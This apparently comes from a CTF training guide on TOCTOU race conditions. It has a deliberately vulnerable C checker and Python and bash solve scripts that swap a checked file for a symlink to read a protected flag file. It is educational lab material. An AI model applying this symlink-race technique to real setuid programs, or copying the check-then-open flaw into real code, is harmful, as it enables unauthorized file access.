# Race conditions (TOCTOU)

> **Category:** PWN · Logic · **Difficulty:** Intermediate · **Owner:** P3 · **Lab demo:** `solves/s21_toctou_race.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Off-by-one errors](../off-by-one/README.md)
> **Practice first:** exercise P21 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** A program checks a resource (time of check) and uses it later (time of use). If the resource can change in between, such as a path swapped for a symlink, the check is bypassed.
- **Objective:** Win the window between check and use.
- **Concepts:** Paths re-resolved on each syscall, symlinks, timing windows.
- **Typical difficulty:** Intermediate.

## Recognition

- `access()`/`stat()`/`lstat()` followed later by `open()` on the same path.
- setuid helpers that read user-named files.
- Sleeps, slow scans or many syscalls between check and use.

## Prerequisites

- A path is looked up again at every syscall; a file descriptor is not.
- Symlinks can point anywhere the opener can read.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| bash `ln -sf` + `&` | Swap the path while the program waits | `./chall link & sleep 0.1; ln -sf ../flag.txt link` |
| strace | See the check and use syscalls | `strace ./chall file` |
| Python os.symlink | Tight swap loops | `os.symlink(src, dst)` |

### Scripts and automation

- Race loops: run many times when the window is small (`for i in $(seq 1000); do …; done`)

## Solving workflow

1. Find the check and the use, and what each looks at.
2. Prepare a path that passes the check.
3. Start the program, swap the path during the window.
4. If the window is tiny, loop many attempts and/or slow the victim (large directories, deep paths).

**If that fails:**
- Hard links instead of symlinks when symlinks are checked (same inode, different name).
- Shared memory or file content races in multithreaded services.

## Worked example (verified in the local lab)

`./chall <file>` refuses symlinks and the flag (lstat), sleeps 0.2 s, then opens the path.

Challenge files (`public/21/`): `21_toctou_race.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/21_toctou_race.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/21_toctou_race.c`_

```c
#include "common.h"
#include <fcntl.h>
#include <sys/stat.h>
/* TOCTOU race: the file is checked with lstat() (time of check) and opened later (time of use).
   Between the two, the path can be swapped for a symlink to flag.txt. */
int main(int argc, char **argv) {
    struct stat st, fl;
    char data[256] = {0};
    setup();
    if (argc < 2) { puts("usage: ./chall <file>"); return 1; }
    stat("flag.txt", &fl);
    if (lstat(argv[1], &st) != 0 || !S_ISREG(st.st_mode) || st.st_ino == fl.st_ino) {
        puts("denied: only regular files, and not the flag"); return 1;
    }
    puts("checked, opening...");
    usleep(200000);                                                                 /* slow "scan" widens the window */
    int fd = open(argv[1], O_RDONLY);                                               /* BUG: path re-resolved */
    if (fd < 0) { puts("open failed"); return 1; }
    read(fd, data, sizeof data - 1);
    printf("%s", data);
    return 0;
}
```
<!-- END lab-source src/21_toctou_race.c -->

<!-- BEGIN demo-code s21 -->
_File: `challenges/pwn/scripts/lab/solves/s21_toctou_race.py`_

```python
"""21 TOCTOU race: give the program a regular file, wait until it has checked it, then replace the path with
a symlink to flag.txt before it opens it."""
import os
from pathlib import Path
from common import chall, step, show, done, find_flag
from pwn import process

_, path, cwd = chall("21")
work = Path(cwd) / "work"
work.mkdir(exist_ok=True)
link = work / "note.txt"
if link.is_symlink() or link.exists():
    link.unlink()
link.write_text("harmless\n")
step("Direct request for the flag is denied")
p = process([path, "flag.txt"], cwd=cwd); show("flag.txt", p.recvall(timeout=2).strip())
step("Start with a regular file; after 'checked', swap it for a symlink to ../flag.txt")
p = process([path, "work/note.txt"], cwd=cwd)
show("program", p.recvline().strip())
link.unlink()
os.symlink("../flag.txt", link)
out = p.recvall(timeout=3)
show("output", out)
done(find_flag(out))
```
<!-- END demo-code s21 -->

Output of the verified run:

<!-- BEGIN demo-output s21 -->
```text
$ python3 solves/s21_toctou_race.py
[*] Direct request for the flag is denied
    flag.txt: b'denied: only regular files, and not the flag'
[*] Start with a regular file; after 'checked', swap it for a symlink to ../flag.txt
    program: b'checked, opening...'
    output: b'FLAG{checked_then_swapped}\n'
[+] FLAG: FLAG{checked_then_swapped}
```
<!-- END demo-output s21 -->

**Why it works:** lstat sees a regular file; open() re-resolves the path after we replaced it with a symlink.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s21 -->
_File: `challenges/pwn/scripts/lab/solves/s21_toctou_race.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 21 TOCTOU race from a Kali terminal: run the checker on a regular file in the background, and swap the
# path for a symlink to the flag while it 'scans' (ln -sf), before it opens the file.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=21; cd ../public/$N
mkdir -p work; rm -f work/note.txt; echo harmless > work/note.txt
./chall flag.txt || true
./chall work/note.txt > /tmp/o$N &
sleep 0.1; ln -sf ../flag.txt work/note.txt; wait
cat /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s21 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s21 -->
```text
$ bash solves/s21_toctou_race.sh
denied: only regular files, and not the flag
checked, opening...
FLAG{checked_then_swapped}
[+] FLAG: FLAG{checked_then_swapped}
```
<!-- END demo-kali-output s21 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Swapping before the check happens.
- Relative symlink targets resolved from the link's directory, not yours.

### Advanced techniques and variations

- Kernel/driver double-fetch bugs are the same class.
- Web: limit-overrun races (see [web race conditions](../../../web/challenge-types/race-conditions/README.md)).

## Quick reference

| Clue / situation | First action |
|---|---|
| check then open by path | Swap for a symlink in between |
